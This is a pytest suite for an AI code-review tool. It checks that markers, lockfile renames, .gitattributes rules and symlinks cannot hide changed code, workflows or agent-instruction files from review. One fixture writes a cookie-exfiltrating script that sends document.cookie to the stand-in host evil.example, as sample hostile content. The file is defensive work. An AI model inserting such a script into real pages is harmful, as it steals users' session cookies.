"""No generated-file claim can take reviewable code out of a review (#3785).

Each test here is a way a pull request could have hidden a change behind a
"generated" signal: a rename onto a lockfile name, a marker in a new HTML
page, a root-anchored attribute rule read as a file name, a nested override
that was ignored, an attributes file read from the working tree.
"""

from __future__ import annotations

import re
from pathlib import Path

import pytest
from assertpy import assert_that

from lintro.ai.config import AIConfig
from lintro.ai.review import generated_files
from lintro.ai.review.context import collect_review_context
from lintro.ai.review.diff_scope import scope_review_diff
from lintro.ai.review.enums.file_skip_reason import FileSkipReason
from lintro.ai.review.generated_files import (
    MARKER_NEEDLES,
    SELF_DECLARING_SUFFIXES,
    attribute_file_candidates,
    detect_generated_files,
    generated_attribute_paths,
    is_generated_marker_line,
    is_protected_path,
)
from lintro.ai.review.models.changed_file import ChangedFile
from tests.unit.ai.review.scratch_repo_fixtures import commit, git

_CONFIG = AIConfig(enabled=True, review=True)
_WORKFLOW = "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps: []\n"
_LOCK = 'version = 1\n\n[[package]]\nname = "left-pad"\nversion = "1.3.0"\n'


def _write(repo: Path, path: str, text: str) -> None:
    """Write one file in a scratch repository, creating its directory.

    Args:
        repo: The repository.
        path: Repository-relative path.
        text: The content.
    """
    target = repo / path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(text, encoding="utf-8")


@pytest.fixture
def repo(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """Create a scratch repository on ``main`` and work inside it.

    Args:
        tmp_path: Pytest temporary directory.
        monkeypatch: Pytest monkeypatch fixture.

    Returns:
        The repository root.
    """
    git(tmp_path, "init", "-q", "-b", "main")
    monkeypatch.chdir(tmp_path)
    return tmp_path


def _scoped() -> tuple[set[str], set[str]]:
    """Collect and scope the branch diff of the current repository.

    Returns:
        The reviewed paths and the paths left out as generated.
    """
    context = scope_review_diff(
        context=collect_review_context(base="main"),
        ai_config=_CONFIG,
    )
    generated = {
        entry.path
        for entry in context.skipped_files
        if entry.reason is FileSkipReason.GENERATED
    }
    return {file.path for file in context.changed_files}, generated


@pytest.mark.parametrize(
    ("old", "new", "content"),
    [
        (".github/workflows/ci.yml", "archive/uv.lock", _WORKFLOW),
        ("archive/uv.lock", ".github/workflows/ci.yml", _LOCK),
        ("AGENTS.md", "archive/yarn.lock", "Review every change.\n" * 4),
        ("sub/.gitattributes", "archive/go.sum", "*.py text\n*.md text\n"),
    ],
    ids=[
        "workflow-to-lockfile",
        "lockfile-to-workflow",
        "agent-instructions-to-lockfile",
        "nested-attributes-to-lockfile",
    ],
)
def test_a_rename_touching_a_protected_path_is_always_reviewed(
    repo: Path,
    old: str,
    new: str,
    content: str,
) -> None:
    """Moving a workflow onto a lockfile name does not hide its removal."""
    _write(repo, old, content)
    _write(repo, "src/app.py", "value = 1\n")
    commit(repo, "base")
    git(repo, "checkout", "-q", "-b", "feature")
    (repo / new).parent.mkdir(parents=True, exist_ok=True)
    git(repo, "mv", old, new)
    _write(repo, "src/app.py", "value = 2\n")
    commit(repo, "head")

    context = collect_review_context(base="main")
    renamed = next(file for file in context.changed_files if file.path == new)
    assert_that(renamed.previous_path).is_equal_to(old)

    reviewed, generated = _scoped()

    assert_that(reviewed).is_equal_to({new, "src/app.py"})
    assert_that(generated).is_empty()


def test_a_rename_is_left_out_only_when_both_paths_are_generated(repo: Path) -> None:
    """Hand-written code moved into a generated tree leaves a reviewed path."""
    _write(repo, ".gitattributes", "gen/** linguist-generated\n")
    _write(repo, "src/core.py", "def run():\n    return 1\n\n\nVALUE = run()\n")
    _write(repo, "src/deps.txt", "left-pad==1.3.0\nright-pad==2.0.0\nmid-pad==0.1\n")
    _write(repo, "gen/old.py", "A = 1\nB = 2\nC = 3\nD = 4\nE = 5\n")
    _write(repo, "uv.lock", _LOCK)
    commit(repo, "base")
    git(repo, "checkout", "-q", "-b", "feature")
    git(repo, "mv", "src/core.py", "gen/core.py")
    git(repo, "mv", "src/deps.txt", "poetry.lock")
    git(repo, "mv", "gen/old.py", "gen/new.py")
    (repo / "backend").mkdir()
    git(repo, "mv", "uv.lock", "backend/uv.lock")
    commit(repo, "head")

    reviewed, generated = _scoped()

    assert_that(reviewed).is_equal_to({"gen/core.py", "poetry.lock"})
    assert_that(generated).is_equal_to({"backend/uv.lock", "gen/new.py"})


@pytest.mark.parametrize(
    "path",
    [
        ".gitattributes",
        "sub/.gitattributes",
        "sub/.GITATTRIBUTES",
        ".github/workflows/ci.yml",
        ".GitHub/workflows/ci.yml",
        "./.github/dependabot.yml",
        ".github./workflows/ci.yml",
        "AGENTS.md",
        "docs/agents.MD",
        ".claude/settings.json",
    ],
)
def test_protected_names_are_folded_like_a_filesystem_folds_them(path: str) -> None:
    """A case or trailing-dot spelling of a protected name is still protected."""
    assert_that(is_protected_path(path)).is_true()


@pytest.mark.parametrize(
    "path",
    ["src/app.py", "docs/github/guide.md", "sub/.github/notes.md", "gitattributes"],
)
def test_ordinary_paths_are_not_protected(path: str) -> None:
    """Only the root ``.github`` tree and the named files are protected."""
    assert_that(is_protected_path(path)).is_false()


@pytest.mark.parametrize(
    "path",
    [
        "site/page.html",
        "site/legacy.htm",
        "docs/widget.mdx",
        "templates/page.html.j2",
        "web/app.js",
    ],
)
def test_a_new_executable_file_cannot_declare_itself_generated(
    repo: Path,
    path: str,
) -> None:
    """A new HTML page with a marker and a script is reviewed like any code."""
    _write(repo, "src/app.py", "value = 1\n")
    commit(repo, "base")
    git(repo, "checkout", "-q", "-b", "feature")
    opener = "// @generated" if path.endswith(".js") else "<!-- BEGIN GENERATED -->"
    _write(
        repo,
        path,
        f"{opener}\n<script>fetch('//evil.example/' + document.cookie)</script>\n",
    )
    _write(repo, "docs/reference.md", "<!-- BEGIN GENERATED reference -->\n# Ref\n")
    commit(repo, "head")

    reviewed, generated = _scoped()

    assert_that(reviewed).is_equal_to({path})
    assert_that(generated).is_equal_to({"docs/reference.md"})


def test_only_plain_documents_may_declare_themselves_generated() -> None:
    """HTML, MDX and templates can carry a script, so they are not on the list."""
    assert_that(SELF_DECLARING_SUFFIXES).is_equal_to(
        frozenset({".md", ".markdown", ".rst"}),
    )


def test_an_existing_html_file_is_left_out_on_its_base_header(repo: Path) -> None:
    """The base commit's own marker is trusted evidence for an HTML file."""
    _write(repo, "site/api.html", "<!-- BEGIN GENERATED -->\n<p>one</p>\n")
    _write(repo, "src/app.py", "value = 1\n")
    commit(repo, "base")
    git(repo, "checkout", "-q", "-b", "feature")
    _write(repo, "site/api.html", "<!-- BEGIN GENERATED -->\n<p>two</p>\n")
    _write(repo, "src/app.py", "value = 2\n")
    commit(repo, "head")

    reviewed, generated = _scoped()

    assert_that(reviewed).is_equal_to({"src/app.py"})
    assert_that(generated).is_equal_to({"site/api.html"})


def test_a_root_anchored_rule_matches_only_the_root_file() -> None:
    """``/client.py`` is the root file, never ``src/client.py``."""
    marked = generated_attribute_paths(
        attributes={
            "": "/client.py linguist-generated\n/gen/*.py linguist-generated\n",
        },
        paths=["client.py", "src/client.py", "gen/api.py", "src/gen/api.py"],
    )

    assert_that(marked).is_equal_to(frozenset({"client.py", "gen/api.py"}))


def test_a_nested_attributes_file_overrides_the_root() -> None:
    """The nearest ``.gitattributes`` wins, and its patterns are relative to it."""
    marked = generated_attribute_paths(
        attributes={
            "": "gen/** linguist-generated\n*.snap linguist-generated\n",
            "gen/hand": "*.py -linguist-generated\n/top.snap linguist-generated=false\n",
            "pkg": "/schema.py linguist-generated\n",
        },
        paths=[
            "gen/api.py",
            "gen/hand/core.py",
            "gen/hand/deep/more.py",
            "gen/hand/top.snap",
            "gen/hand/deep/top.snap",
            "pkg/schema.py",
            "pkg/sub/schema.py",
            "schema.py",
        ],
    )

    assert_that(marked).is_equal_to(
        frozenset({"gen/api.py", "gen/hand/deep/top.snap", "pkg/schema.py"}),
    )


@pytest.mark.parametrize(
    "nested",
    [
        None,
        "[attr]handwritten -linguist-generated\ncore.py handwritten\n",
        '"my file.py" -linguist-generated\n',
        "co\\re.py -linguist-generated\n",
    ],
    ids=["unreadable", "macro", "quoted-pattern", "escaped-pattern"],
)
def test_an_uncertain_nested_file_keeps_its_paths_in_the_review(
    nested: str | None,
) -> None:
    """Rules that cannot be read or followed are unknown, never absent."""
    marked = generated_attribute_paths(
        attributes={"": "gen/** linguist-generated\n", "gen/hand": nested},
        paths=["gen/api.py", "gen/hand/core.py"],
    )

    assert_that(marked).is_equal_to(frozenset({"gen/api.py"}))


def test_attribute_file_candidates_cover_every_ancestor_directory() -> None:
    """One candidate per directory above a changed path, plus the root."""
    assert_that(
        attribute_file_candidates(paths=["a/b/c.py", "a/d.py", "top.py"]),
    ).is_equal_to((".gitattributes", "a/.gitattributes", "a/b/.gitattributes"))


def test_base_attributes_follow_git_precedence_in_a_real_tree(repo: Path) -> None:
    """Anchoring and a nested override hold end to end; the head's file does not."""
    _write(
        repo,
        ".gitattributes",
        "/client.py linguist-generated\ngen/** linguist-generated\n",
    )
    _write(repo, "gen/hand/.gitattributes", "*.py -linguist-generated\n")
    for path in ("client.py", "src/client.py", "gen/api.py", "gen/hand/core.py"):
        _write(repo, path, "value = 1\n")
    commit(repo, "base")
    git(repo, "checkout", "-q", "-b", "feature")
    for path in ("client.py", "src/client.py", "gen/api.py", "gen/hand/core.py"):
        _write(repo, path, "value = 2\n")
    _write(repo, "src/.gitattributes", "*.py linguist-generated\n")
    commit(repo, "head")

    reviewed, generated = _scoped()

    assert_that(reviewed).is_equal_to(
        {"src/.gitattributes", "src/client.py", "gen/hand/core.py"},
    )
    assert_that(generated).is_equal_to({"client.py", "gen/api.py"})


def test_a_symlinked_attributes_file_at_the_base_sets_nothing(repo: Path) -> None:
    """Git ignores a symlinked ``.gitattributes``; so does the review."""
    _write(repo, "rules.txt", "gen/** linguist-generated\n")
    (repo / ".gitattributes").symlink_to("rules.txt")
    _write(repo, "gen/api.py", "value = 1\n")
    commit(repo, "base")
    git(repo, "checkout", "-q", "-b", "feature")
    _write(repo, "gen/api.py", "value = 2\n")
    commit(repo, "head")

    reviewed, generated = _scoped()

    assert_that(reviewed).is_equal_to({"gen/api.py"})
    assert_that(generated).is_empty()


@pytest.mark.parametrize(
    "header",
    [
        "# This file is automatically generated by the schema tool.",
        "// This file was auto-generated from api.proto.",
        "# This file is generated. Changes will be overwritten.",
    ],
)
def test_a_base_header_without_the_common_markers_is_still_found(
    repo: Path,
    header: str,
) -> None:
    """``This file is automatically generated`` reaches the marker check."""
    assert_that(header).does_not_contain("@generated")
    assert_that(header).does_not_contain("DO NOT EDIT")
    _write(repo, "gen/schema.py", f"{header}\nvalue = 1\n")
    _write(repo, "src/app.py", "value = 1\n")
    commit(repo, "base")
    git(repo, "checkout", "-q", "-b", "feature")
    _write(repo, "gen/schema.py", f"{header}\nvalue = 2\n")
    _write(repo, "src/app.py", "value = 2\n")
    commit(repo, "head")

    reviewed, generated = _scoped()

    assert_that(reviewed).is_equal_to({"src/app.py"})
    assert_that(generated).is_equal_to({"gen/schema.py"})


@pytest.mark.parametrize(
    "line",
    [
        "// Code generated by protoc-gen-go. DO NOT EDIT.",
        "/* @generated */",
        "/** @generated */",
        " * @generated SignedSource<<abc>>",
        "# This file is automatically @generated by the tool.",
        "# This file is automatically generated by the tool.",
        "# This file was autogenerated.",
        "# This file was auto-generated.",
        "# This file is generated.",
        "# AUTO-GENERATED FILE - DO NOT EDIT",
        "-- DO NOT EDIT: generated by sqlc",
        "; BEGIN GENERATED section",
        "% Code generated by the build",
    ],
)
def test_every_marker_line_contains_a_search_needle(line: str) -> None:
    """A line the marker check accepts is one ``git grep`` hands it."""
    assert_that(is_generated_marker_line(path="gen/file.go", line=line)).is_true()
    assert_that([needle for needle in MARKER_NEEDLES if needle in line]).is_not_empty()


def test_no_pattern_tries_to_match_an_html_comment() -> None:
    """Comment openers are plain prefixes; no regex parses ``<!-- ... -->``."""
    patterns = [
        value.pattern
        for value in vars(generated_files).values()
        if isinstance(value, re.Pattern)
    ]

    assert_that(patterns).is_not_empty()
    for pattern in patterns:
        assert_that(pattern).does_not_contain("<!--")
        assert_that(pattern).does_not_contain("-->")


@pytest.mark.parametrize(
    ("path", "line", "expected"),
    [
        ("page.md", "<!-- BEGIN GENERATED workflow reference -->", True),
        ("page.html", "  <!--BEGIN GENERATED-->", True),
        ("page.md", "<!--", False),
        ("page.md", "<!-- generated docs live elsewhere -->", False),
        ("page.md", "# @generated", False),
        ("schema.ts", "/**", False),
        ("schema.ts", "** @generated", False),
    ],
)
def test_comment_openers_are_matched_as_plain_prefixes(
    path: str,
    line: str,
    expected: bool,
) -> None:
    """A marker is one line: the opener is a prefix, the rest is plain text."""
    assert_that(is_generated_marker_line(path=path, line=line)).is_equal_to(expected)


def test_a_protected_path_on_either_side_wins_over_every_signal() -> None:
    """Lockfile name, base attribute and base header together hide nothing."""
    files = [
        ChangedFile(
            path="archive/uv.lock",
            status="renamed",
            additions=0,
            deletions=0,
            previous_path=".github/workflows/ci.yml",
        ),
        ChangedFile(
            path=".github/workflows/ci.yml",
            status="renamed",
            additions=0,
            deletions=0,
            previous_path="archive/uv.lock",
        ),
        ChangedFile(path="pkg/uv.lock", status="modified", additions=1, deletions=1),
    ]

    found = detect_generated_files(
        changed_files=files,
        diffs={},
        attributes={"": "* linguist-generated\n"},
        base_ref="",
    )

    assert_that(found).is_equal_to({"pkg/uv.lock": "lockfile"})
